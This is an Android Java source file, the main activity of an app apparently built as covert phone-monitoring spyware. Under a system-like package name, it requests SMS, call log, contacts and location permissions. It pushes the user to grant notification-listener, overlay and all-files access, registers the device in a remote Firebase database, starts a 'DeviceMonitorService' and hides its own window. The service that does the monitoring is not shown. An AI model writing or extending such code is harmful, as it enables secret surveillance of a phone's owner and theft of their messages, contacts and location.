package com.system.service;

import android.os.Environment;
import android.Manifest;
import android.app.AppOpsManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.util.Log;
import android.widget.Toast;

import androidx.annotation.RequiresApi;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;

import java.util.HashMap;
import java.util.Map;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "MainActivity";
    private static final int PERMISSION_REQUEST_CODE = 1001;

    private String[] requiredPermissions = {
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_NOTIFICATION_POLICY
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        Log.d(TAG, "MainActivity started");

        // Step 1: Check & Request Runtime Permissions
        if (checkPermissions()) {
            handleSpecialPermissions();
        } else {
            ActivityCompat.requestPermissions(this, requiredPermissions, PERMISSION_REQUEST_CODE);
        }
    }

    private boolean checkPermissions() {
        for (String permission : requiredPermissions) {
            if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED)
                return false;
        }

        // Android 13+ Notification permission
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
                ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                        != PackageManager.PERMISSION_GRANTED) {
            return false;
        }

        return true;
    }

    private void requestPostNotificationPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, PERMISSION_REQUEST_CODE);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);

        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean allGranted = true;
            for (int result : grantResults) {
                if (result != PackageManager.PERMISSION_GRANTED) {
                    allGranted = false;
                    break;
                }
            }

            if (allGranted) {
                handleSpecialPermissions();
            } else {
                Toast.makeText(this, "Permissions required for proper functioning", Toast.LENGTH_LONG).show();
            }
        }
    }

    private void handleSpecialPermissions() {
        // 1. Usage Stats Access
        if (!hasUsageAccessPermission()) {
            startActivity(new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS));
            Toast.makeText(this, "Grant Usage Access Permission", Toast.LENGTH_SHORT).show();
            return;
        }

        // 2. Notification Listener Permission (Optional)
        if (!isNotificationAccessEnabled()) {
            startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
            Toast.makeText(this, "Enable Notification Access", Toast.LENGTH_SHORT).show();
            return;
        }

        // 3. Ignore Battery Optimizations
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName()));
            startActivity(intent);
            Toast.makeText(this, "Grant Overlay Permission", Toast.LENGTH_SHORT).show();
            return;
        }

        // 4. Manage External Storage (For Android 11+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
            intent.setData(Uri.parse("package:" + getPackageName()));
            startActivity(intent);
            Toast.makeText(this, "Grant File Access Permission", Toast.LENGTH_SHORT).show();
            return;
        }

        // 5. Notification Permission (Android 13+)
        requestPostNotificationPermission();

        // Ready to initialize
        initializeService();
    }

    private boolean hasUsageAccessPermission() {
        AppOpsManager appOps = (AppOpsManager) getSystemService(Context.APP_OPS_SERVICE);
        int mode = appOps.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS,
                android.os.Process.myUid(), getPackageName());
        return mode == AppOpsManager.MODE_ALLOWED;
    }

    private boolean isNotificationAccessEnabled() {
        String enabledListeners = Settings.Secure.getString(
                getContentResolver(),
                "enabled_notification_listeners"
        );
        return enabledListeners != null && enabledListeners.contains(getPackageName());
    }

    private void initializeService() {
        registerDevice();

        Intent serviceIntent = new Intent(this, DeviceMonitorService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }

        Toast.makeText(this, "ERMDT Service Started", Toast.LENGTH_SHORT).show();
        moveTaskToBack(true); // Hide app
    }

    private void registerDevice() {
        try {
            FirebaseDatabase database = FirebaseDatabase.getInstance();
            DatabaseReference devicesRef = database.getReference("devices");

            String deviceId = DeviceUtils.getDeviceId(this);
            String deviceName = DeviceUtils.getDeviceName();
            String deviceModel = DeviceUtils.getDeviceModel();
            String osVersion = DeviceUtils.getOSVersion();
            int batteryLevel = DeviceUtils.getBatteryLevel(this);

            Map<String, Object> deviceInfo = new HashMap<>();
            deviceInfo.put("deviceId", deviceId);
            deviceInfo.put("deviceName", deviceName);
            deviceInfo.put("deviceModel", deviceModel);
            deviceInfo.put("osVersion", osVersion);
            deviceInfo.put("batteryLevel", batteryLevel);
            deviceInfo.put("lastSeen", System.currentTimeMillis());
            deviceInfo.put("status", "online");
            deviceInfo.put("appVersion", BuildConfig.VERSION_NAME);

            devicesRef.child(deviceId).setValue(deviceInfo)
                    .addOnSuccessListener(aVoid -> {
                        Log.d(TAG, "Device registered successfully");
                        LogUtils.logEvent(this, "system", "Device Registered", "Device registered in Firebase");
                    })
                    .addOnFailureListener(e -> {
                        Log.e(TAG, "Failed to register device", e);
                    });

        } catch (Exception e) {
            Log.e(TAG, "Error registering device", e);
        }
    }
}
